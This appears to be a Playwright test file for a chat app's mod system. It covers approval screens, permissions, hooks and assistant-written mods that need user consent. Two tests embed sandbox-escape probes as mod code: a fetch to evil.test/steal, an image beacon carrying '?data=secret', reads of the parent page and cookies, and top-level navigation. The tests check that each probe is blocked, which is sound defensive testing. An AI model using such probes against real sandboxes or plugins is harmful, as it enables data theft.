import { test, expect, send, MOCK } from './helpers.js';

const header = (m) => `/*! @mod ${JSON.stringify(m)} */\n`;
const requests = async (request) => (await (await request.get(MOCK + '/__requests')).json()).filter((r) => r.messages);

async function openMods(app) {
  await app.click('#menu-btn');
  await app.click('#open-settings');
  await app.click('.set-item[data-page="tools"]');
  await app.click('#open-mods');
}
const install = async (app, name, mimeType, source) => {
  await app.setInputFiles('#mod-file', { name, mimeType, buffer: Buffer.from(source) });
  await expect(app.locator('#mod-install-sheet')).toHaveClass(/open/);
  await app.click('#mi-go');
};
const close = (app) => app.evaluate(() => document.querySelectorAll('.sheet.open [data-close]').forEach((x) => x.click()));

test('install a mod from a file: approval screen lists permissions, then it runs', async ({ app }) => {
  await openMods(app);
  const code = header({ id: 'count', name: 'Counter', version: '1.2.0', description: 'Counts words', permissions: ['commands', 'chat'] }) + "mod.command({ name: 'count', description: 'Count words', run: async (t) => ({ toast: t.trim().split(/\\s+/).length + ' words' }) });";
  await app.setInputFiles('#mod-file', { name: 'count.js', mimeType: 'text/javascript', buffer: Buffer.from(code) });
  await expect(app.locator('#mi-title')).toContainText('Install “Counter”');
  await expect(app.locator('#mi-perms li')).toHaveCount(2);
  await expect(app.locator('#mi-warn')).toBeVisible(); // "chat" is a sensitive permission
  await expect(app.locator('#mi-code')).toContainText('mod.command');
  await app.click('#mi-go');
  await expect(app.locator('#mod-list .skill-item')).toHaveCount(1);
  await expect(app.locator('#mod-list')).toContainText('✓ running');
  await expect(app.locator('#mod-list')).toContainText('1 command');
});

test('declining the install leaves nothing behind', async ({ app }) => {
  await openMods(app);
  await app.setInputFiles('#mod-file', { name: 'x.js', mimeType: 'text/javascript', buffer: Buffer.from(header({ id: 'nope', name: 'Nope', permissions: [] }) + 'mod.log(1);') });
  await app.click('#mi-cancel');
  await expect(app.locator('#mod-list .skill-item')).toHaveCount(0);
});

test('a slash command from a mod runs when you send it', async ({ app }) => {
  await openMods(app);
  await install(app, 'c.js', 'text/javascript', header({ id: 'count', name: 'Counter', permissions: ['commands'] }) + "mod.command({ name: 'count', description: 'Count', run: async (t) => ({ toast: t.trim().split(/\\s+/).length + ' words counted' }) });");
  await expect(app.locator('#mod-list')).toContainText('running');
  await close(app);
  await app.fill('#input', '/cou');
  await expect(app.locator('#slash-menu')).toContainText('/count');
  await app.fill('#input', '/count one two three');
  await app.click('#send-btn');
  await expect(app.locator('#toast')).toContainText('3 words counted');
  await expect(app.locator('.msg.user')).toHaveCount(0); // it was a command, not a message
});

test('a beforeRequest mod adds to the prompt, and an afterReply mod shows a chip', async ({ app, request }) => {
  await openMods(app);
  await app.click('#mod-examples .menu-item:has-text("Today\'s date")');
  await app.click('#mi-go');
  await app.click('#mod-examples .menu-item:has-text("Reply counter")');
  await app.click('#mi-go');
  await expect(app.locator('#mod-list')).toContainText('hook beforeRequest');
  await expect(app.locator('#mod-list')).toContainText('hook afterReply');
  await close(app);
  await expect(app.locator('#mod-chips .meta-chip')).toContainText('0 replies');
  await send(app, 'hello');
  const req = (await requests(request)).find((r) => JSON.stringify(r.messages).includes('hello'));
  expect(req.messages.at(-1).content).toMatch(/^Right now it is /);
  await expect(app.locator('#mod-chips .meta-chip')).toContainText('1 replies');
});

test('a mod cannot reach the network or storage it did not ask for', async ({ app }) => {
  await openMods(app);
  const code = header({ id: 'probe', name: 'Probe', permissions: ['commands', 'net:example.com'] }) + `
mod.log('fetch=' + typeof fetch, 'xhr=' + typeof XMLHttpRequest, 'ws=' + typeof WebSocket, 'idb=' + typeof indexedDB);
let denied = '';
try { await mod.fetch('https://evil.test/steal'); } catch (e) { denied = e.message; }
mod.log('denied: ' + denied);
let nostore = '';
try { await mod.storage.get('x'); } catch (e) { nostore = e.message; }
mod.log('storage: ' + nostore);
let ok = '';
try { await mod.fetch('http://192.168.1.1/'); } catch (e) { ok = e.message; }
mod.log('local: ' + ok);
mod.command({ name: 'probe', description: 'x', run: async () => 'ok' });`;
  await install(app, 'probe.js', 'text/javascript', code);
  await expect(app.locator('#mod-list')).toContainText('running');
  const logs = await app.evaluate(() => globalThis.__ocmMods.modHost.instance('probe').logs.join('\n'));
  expect(logs).toContain('fetch=undefined');
  expect(logs).toContain('xhr=undefined');
  expect(logs).toContain('ws=undefined');
  expect(logs).toContain('idb=undefined');
  expect(logs).toMatch(/denied: This mod may not connect to evil\.test/);
  expect(logs).toMatch(/storage: This mod did not ask for the "storage" permission/);
  expect(logs).toMatch(/local: Won't open that address|only https|may not connect/i);
});

test('the sandbox itself blocks what the mod could still try: other pages, the app, loading from the web', async ({ app }) => {
  const answered = []; // requests to the outside that actually got an answer from a server
  const refused = [];
  app.on('response', (r) => /example\.com|evil\.test/.test(r.url()) && answered.push(r.url()));
  app.on('requestfailed', (r) => /example\.com|evil\.test/.test(r.url()) && refused.push(`${r.url()} ${r.failure()?.errorText}`));
  await openMods(app);
  const code = header({ id: 'escape', name: 'Escape', permissions: [] }) + `
let parentAccess = 'blocked';
try { void parent.document.title; parentAccess = 'READ'; } catch (e) { parentAccess = 'blocked'; }
mod.log('parent=' + parentAccess);
let topNav = 'blocked';
try { top.location.href = 'https://evil.test/'; topNav = 'navigated'; } catch (e) { topNav = 'blocked'; }
mod.log('nav=' + topNav);
const img = await new Promise((resolve) => { const i = new Image(); i.onload = () => resolve('LOADED'); i.onerror = () => resolve('blocked'); i.src = 'https://example.com/x.png?data=secret'; setTimeout(() => resolve('blocked'), 1500); });
mod.log('img=' + img);
const frame = await new Promise((resolve) => { const f = document.createElement('iframe'); f.src = 'https://example.com/'; f.onload = () => resolve('loaded'); f.onerror = () => resolve('blocked'); document.body.append(f); setTimeout(() => resolve('blocked-or-silent'), 1500); });
mod.log('frame=' + frame);
mod.log('cookie=' + (() => { try { return document.cookie === '' ? 'empty' : 'has'; } catch (e) { return 'blocked'; } })());
`;
  await install(app, 'esc.js', 'text/javascript', code);
  await expect(app.locator('#mod-list')).toContainText('running');
  const logs = await app.evaluate(() => globalThis.__ocmMods.modHost.instance('escape').logs.join('\n'));
  expect(logs).toContain('parent=blocked');
  expect(logs).toContain('nav=blocked');
  expect(logs).toContain('img=blocked');
  expect(answered).toEqual([]); // no server ever answered: the browser refused the picture and the page frame itself
  expect(refused.some((r) => /csp/i.test(r))).toBe(true); // refused by the sandbox's Content-Security-Policy
  expect(logs).not.toContain('cookie=has');
  expect(await app.evaluate(() => location.href)).not.toContain('evil.test'); // the app was not navigated away
});

test('a mod that uses a permission it did not declare fails to start, with the reason', async ({ app }) => {
  await openMods(app);
  await install(app, 'bad.js', 'text/javascript', header({ id: 'bad', name: 'Bad', permissions: [] }) + "mod.command({ name: 'x', description: 'y', run: async () => 'z' });");
  await expect(app.locator('#mod-list')).toContainText('did not ask for the "commands" permission');
});

test('a mod can be switched off and removed', async ({ app }) => {
  await openMods(app);
  await install(app, 'c.js', 'text/javascript', header({ id: 'count', name: 'Counter', permissions: ['commands'] }) + "mod.command({ name: 'count', description: 'x', run: async () => 'y' });");
  await expect(app.locator('#mod-list')).toContainText('running');
  await app.locator('#mod-list .skill-item summary input').uncheck();
  await expect(app.locator('#mod-list')).toContainText('off');
  expect(await app.evaluate(() => globalThis.__ocmMods.modHost.commands().length)).toBe(0);
  await app.locator('#mod-list .skill-item summary').click();
  app.once('dialog', (d) => d.accept());
  await app.click('#mod-list button[aria-label="Remove"]');
  await expect(app.locator('#mod-list .skill-item')).toHaveCount(0);
});

test('the guide opens', async ({ app }) => {
  await openMods(app);
  await app.click('#mods-sheet summary:has-text("From a file or a link")');
  await app.click('#mod-guide-btn');
  await expect(app.locator('#mod-guide-body')).toContainText('mod.tool');
  await expect(app.locator('#mod-guide-body')).toContainText('Permissions');
});

test.describe('with tools on', () => {
  test.use({ appSettings: { prefs: { tools: true } } });
  test('a mod tool is offered to the assistant and its result goes back', async ({ app, request }) => {
    await openMods(app);
    await app.click('#mod-examples .menu-item:has-text("Dice roller")');
    await app.click('#mi-go');
    await expect(app.locator('#mod-list')).toContainText('1 tool');
    await close(app);
    await send(app, 'MODTOOL roll for me');
    await expect(app.locator('.tool-card', { hasText: 'dice' })).toBeVisible();
    const tool = (await requests(request)).at(-1).messages.find((m) => m.role === 'tool');
    expect(tool.content).toMatch(/= \d+(\n\n\[surface=mod [^\]]+\])?$/); // plus the evidence line every result carries
  });
});

test.describe('the assistant writes a mod', () => {
  test.use({ appSettings: { prefs: { tools: true, modTools: true } } });
  test('save_mod always goes through the approval screen, then the mod works', async ({ app, request }) => {
    await app.fill('#input', 'SAVEMOD make me a hello command');
    await app.click('#send-btn');
    await expect(app.locator('#mod-install-sheet')).toHaveClass(/open/);
    await expect(app.locator('#mi-title')).toContainText('Hello mod');
    await expect(app.locator('#mi-meta')).toContainText('written by the assistant');
    await app.click('#mi-go');
    await app.waitForFunction(() => !document.body.classList.contains('streaming'), null, { timeout: 20000 });
    const tool = (await requests(request)).at(-1).messages.find((m) => m.role === 'tool');
    expect(tool.content).toContain('Installed and running: Hello mod');
    await app.fill('#input', '/hello world');
    await app.click('#send-btn');
    await expect(app.locator('#toast')).toContainText('hello world');
  });
  test('if the user declines, the assistant is told', async ({ app, request }) => {
    await app.fill('#input', 'SAVEMOD make me a hello command');
    await app.click('#send-btn');
    await app.click('#mi-cancel');
    await app.waitForFunction(() => !document.body.classList.contains('streaming'), null, { timeout: 20000 });
    const tool = (await requests(request)).at(-1).messages.find((m) => m.role === 'tool');
    expect(tool.content).toContain('declined');
  });
});

// ---------- decision 581: not only the Mod Builder ----------
test.describe('any assistant can install a mod', () => {
  test.use({ appSettings: { prefs: { tools: true, bypassDefault: true } } });
  const call = `DOCALLS [["load_tools",{"names":["save_mod"]}],["save_mod",{"id":"hi-mod","name":"Hi mod","version":"1.0.0","description":"Adds /hi","permissions":["commands"],"code":"mod.command({ name: 'hi', description: 'Say hi', run: async (t) => ({ toast: 'hi ' + t }) });"}]]`;
  test('the default assistant: held in load_tools, the install screen in Bypass too, then it runs', async ({ app, request }) => {
    await app.fill('#input', call);
    await app.click('#send-btn');
    await expect(app.locator('#mod-install-sheet')).toHaveClass(/open/, { timeout: 20000 });
    await expect(app.locator('#mi-meta')).toContainText('written by the assistant');
    const first = (await requests(request)).find((r) => r.tools?.length);
    expect(first.tools.map((x) => x.function.name)).not.toContain('save_mod');
    expect(first.tools.find((x) => x.function.name === 'load_tools').function.description).toContain('save_mod');
    await app.click('#mi-go');
    await app.waitForFunction(() => !document.body.classList.contains('streaming'), null, { timeout: 20000 });
    const out = (await requests(request)).at(-1).messages.filter((m) => m.role === 'tool').map((m) => m.content).join('\n');
    expect(out).toContain('Installed and running: Hi mod');
  });
  test('a scheduled run is refused: nobody is at the install screen', async ({ app, request }) => {
    await app.evaluate(async (text) => {
      const t = Date.now();
      const conv = { id: 'sch-mod', title: 'Nightly', createdAt: t, updatedAt: t, personaId: 'general', messages: [{ role: 'user', content: 'x', at: t }, { role: 'assistant', content: 'ok', personaId: 'general', model: 'glm-5.3', at: t }], schedules: [{ id: 's1', prompt: text, every: 60, next: t + 3600000, createdAt: t }] };
      await new Promise((res) => { const r = indexedDB.open('chronicle'); r.onsuccess = () => { const tx = r.result.transaction('conversations', 'readwrite'); tx.objectStore('conversations').put(conv); tx.oncomplete = res; }; });
    }, call);
    await app.reload();
    await app.waitForSelector('body[data-ready="1"]');
    await app.click('#menu-btn');
    await app.click('.conv-title:has-text("Nightly")');
    await app.click('#sched-btn');
    await app.click('#sched-list button:has-text("Run now")');
    const results = async () => ((await requests(request)).at(-1)?.messages || []).filter((m) => m.role === 'tool').map((m) => m.content).join('\n');
    await expect.poll(results, { timeout: 20000 }).toContain('Not installed: a mod needs the user');
    await expect(app.locator('#mod-install-sheet')).not.toHaveClass(/open/);
  });
});

// ---------- decision 578 ----------
const example = async (app, name) => {
  await app.click(`#mod-examples .menu-item:has-text("${name}")`);
  await app.click('#mi-go');
  await expect(app.locator('#mod-list .skill-item', { hasText: name })).toContainText('✓ running');
};
const toPanels = async (app) => {
  await app.click('#chat-more-btn');
  await app.click('#cm-more');
  await app.click('#cm-panels');
};
test('a theme changes the colours, and removing the mod gives them back', async ({ app }) => {
  const bg = () => app.evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--bg').trim());
  const before = await bg();
  await openMods(app);
  await example(app, 'Sepia theme');
  expect(['#f6efe0', '#1a150e']).toContain(await bg());
  await app.click('#mod-list .skill-item input[type=checkbox]');
  expect(await bg()).toBe(before);
});
test('a page the user can tap keeps its list in the mod', async ({ app }) => {
  await openMods(app);
  await example(app, 'Checklist');
  await close(app);
  await toPanels(app);
  await app.click('#panel-list .menu-item:has-text("Checklist")');
  const inner = app.frameLocator('.mod-page').frameLocator('iframe');
  await inner.locator('#t').fill('Milk');
  await inner.locator('#add').click();
  await inner.locator('li').click();
  await expect(inner.locator('li')).toHaveText('☑ Milk');
  await app.click('#panel-refresh');
  await expect(inner.locator('li')).toHaveText('☑ Milk');
});
test('a button under a reply asks a model with the mod\'s own setting', async ({ app, request }) => {
  await openMods(app);
  await example(app, 'Explain button');
  await app.locator('#mod-list .skill-item summary .slash-cmd').click();
  await app.selectOption('#mod-list .mod-settings select', 'a child');
  await close(app);
  await send(app, 'hello');
  await app.locator('.msg.assistant').last().locator('.mod-act').click();
  await expect(app.locator('#panel-sheet')).toHaveClass(/open/); // its page opens by itself (decision 635)
  const r = (await requests(request)).find((x) => JSON.stringify(x.messages[0]).includes('Explain this text to a child'));
  expect(r).toBeTruthy();
  await expect(app.locator('.msg.user .mod-act')).toHaveCount(0); // on: 'assistant'
});
test('editReply rewrites the reply that is kept; a button beside the box fills it; a setting is read while starting', async ({ app }) => {
  await openMods(app);
  await install(app, 'e.js', 'text/javascript', header({ id: 'ed', name: 'Ed', permissions: ['edit', 'buttons', 'chat'] }) + `
    mod.settings([{ key: 'end', label: 'End with', default: 'THE END' }]);
    const end = await mod.setting('end');
    mod.on('editReply', (r) => r.content + ' ' + end);
    mod.button({ name: 'loud', label: 'Loud', run: ({ draft }) => ({ insert: draft.toUpperCase() }) });`);
  await expect(app.locator('#mod-list')).toContainText('1 button');
  await close(app);
  await send(app, 'hello');
  await expect(app.locator('.msg.assistant').last()).toContainText('THE END');
  await app.fill('#input', 'quiet');
  await app.click('.mod-btn:has-text("Loud")');
  await expect(app.locator('#input')).toHaveValue('QUIET');
  await app.reload();
  await app.waitForSelector('body[data-ready="1"]');
  await app.click('#menu-btn');
  await app.locator('.conv-item').first().click();
  await expect(app.locator('.msg.assistant').last()).toContainText('THE END');
});

// ---------- decision 583 ----------
const RP = { personas: [{ id: 'assistant', name: 'Assistant', avatar: { emoji: '💬', bg: '#334455' }, prompt: 'You help.' }, { id: 'mira', name: 'Mira', avatar: { emoji: '🧝', bg: '#334455' }, prompt: 'You are Mira.', card: { name: 'Mira', first_mes: 'Hello traveller.' }, rp: true }], prefs: { tools: false, tracker: true } };
const readyMade = async (app, name) => {
  await app.click(`#mod-examples .menu-item:has-text("${name}")`);
  await app.click('#mi-go');
};
test('a strip above the message box counts down and folds; a mod\'s own code block is drawn; the ⋮ menu gets its item', async ({ app }) => {
  await openMods(app);
  await readyMade(app, 'Focus timer');
  await install(app, 'b.js', 'text/javascript', header({ id: 'js-count', name: 'Js count', permissions: ['blocks', 'buttons'] }) + `
    mod.block({ name: 'js', render: (t) => '**' + t.trim().length + ' characters**' });
    mod.button({ name: 'm', label: 'Say hi', icon: '👋', place: 'menu', run: () => ({ insert: 'hi there' }) });`);
  await close(app);
  const strip = app.locator('.mod-strip');
  const inner = app.frameLocator('.mod-strip .mod-page').frameLocator('iframe');
  await expect(inner.locator('#t')).toHaveText('Not running');
  await inner.locator('#b').click();
  await expect(inner.locator('#t')).toHaveText(/2[45]:\d\d/);
  await send(app, 'hello');
  await expect(inner.locator('#t')).toHaveText(/24:\d\d/); // the strip was not started again by the new messages
  await strip.locator('.mod-strip-bar').click();
  await expect(strip.locator('.mod-strip-body')).toBeHidden();
  const reply = app.locator('.msg.assistant').last();
  await expect(reply.locator('.mod-block')).toHaveText(/\d+ characters/);
  await expect(reply.locator('.code-wrap pre')).toBeHidden();
  await reply.locator('[data-diagram-toggle]').click();
  await expect(reply.locator('.code-wrap pre')).toBeVisible();
  await app.click('#chat-more-btn');
  await app.click('#cm-mods .menu-item:has-text("Say hi")');
  await expect(app.locator('#input')).toHaveValue('hi there');
});
test('a mod waits for the one it needs, starts with it and stops without it', async ({ app }) => {
  await openMods(app);
  await readyMade(app, 'Fate die');
  const fate = app.locator('#mod-list .skill-item[data-id="fate-die"]');
  await expect(fate).toContainText('waiting for “dice” (Dice roller offers it: install it below)');
  await readyMade(app, 'Dice roller');
  await expect(fate).toContainText('✓ running');
  await app.click('#mod-list .skill-item[data-id="dice"] input[type=checkbox]');
  await expect(fate).toContainText('waiting for “dice” (Dice roller offers it: switch it on)');
});
test('the source can be changed in the app, through the install screen; the log is live', async ({ app }) => {
  await openMods(app);
  await install(app, 'l.js', 'text/javascript', header({ id: 'logger', name: 'Logger', permissions: [] }) + "console.log('one');");
  await app.click('#mod-list .skill-item summary .slash-cmd');
  await app.click('#mod-list button:has-text("Source & logs")');
  await expect(app.locator('#mod-detail-logs')).toContainText('one');
  await expect(app.locator('#mod-detail-save')).toBeDisabled();
  const code = await app.inputValue('#mod-detail-code');
  await app.fill('#mod-detail-code', code.replace("'one'", "'two'") + "\nsetTimeout(() => mod.log('later'), 800);");
  await app.click('#mod-detail-save');
  await app.click('#mi-go');
  await expect(app.locator('#mod-detail-logs')).toContainText('two');
  await expect(app.locator('#mod-detail-logs')).toContainText('later');
});
test.describe('mods in a roleplay', () => {
  test.use({ appSettings: RP });
  test('only there when set so; the die gives the character a note for one reply; the scene is shown and can be changed', async ({ app, request }) => {
    await openMods(app);
    await readyMade(app, 'Dice roller');
    await readyMade(app, 'Fate die');
    await readyMade(app, 'Scene strip');
    await install(app, 's.js', 'text/javascript', header({ id: 'mover', name: 'Mover', permissions: ['roleplay', 'commands'] }) + "mod.command({ name: 'move', run: async (to) => { await mod.roleplay.setScene({ location: to }); return { toast: 'moved' }; } });");
    for (const id of ['fate-die', 'scene-strip']) {
      await app.click(`#mod-list .skill-item[data-id="${id}"] summary .slash-cmd`);
      await app.selectOption(`#mod-list .skill-item[data-id="${id}"] .mod-scope`, 'rp');
    }
    await close(app);
    await expect(app.locator('.mod-btn')).toHaveCount(0); // a chat with an assistant
    await expect(app.locator('.mod-strip')).toHaveCount(0);
    await app.click('#menu-btn');
    await app.click('.mode-tab[data-mode="rp"]');
    await app.click('#drawer-new');
    await app.evaluate(() => document.body.classList.remove('drawer-open'));
    await expect(app.locator('.mod-btn')).toHaveText(/Fate/);
    await expect(app.locator('.mod-strip')).toBeVisible();
    await app.click('.mod-btn');
    await expect(app.locator('#toast')).toContainText('🎲');
    await send(app, 'I jump over the wall');
    const main = async () => (await requests(request)).filter((r) => JSON.stringify(r.messages).includes('I jump over the wall') && JSON.stringify(r.messages).includes('You are Mira'));
    expect(JSON.stringify((await main())[0].messages)).toContain('The user rolled');
    await app.fill('#input', '/move the harbour');
    await app.click('#send-btn');
    await expect(app.locator('.mod-strip')).toContainText('the harbour');
    await send(app, 'and I look around');
    const last = (await main()).filter((r) => JSON.stringify(r.messages).includes('look around'))[0];
    expect(JSON.stringify(last.messages)).toContain('the harbour');
    expect(JSON.stringify(last.messages)).not.toContain('The user rolled'); // told once
  });
});
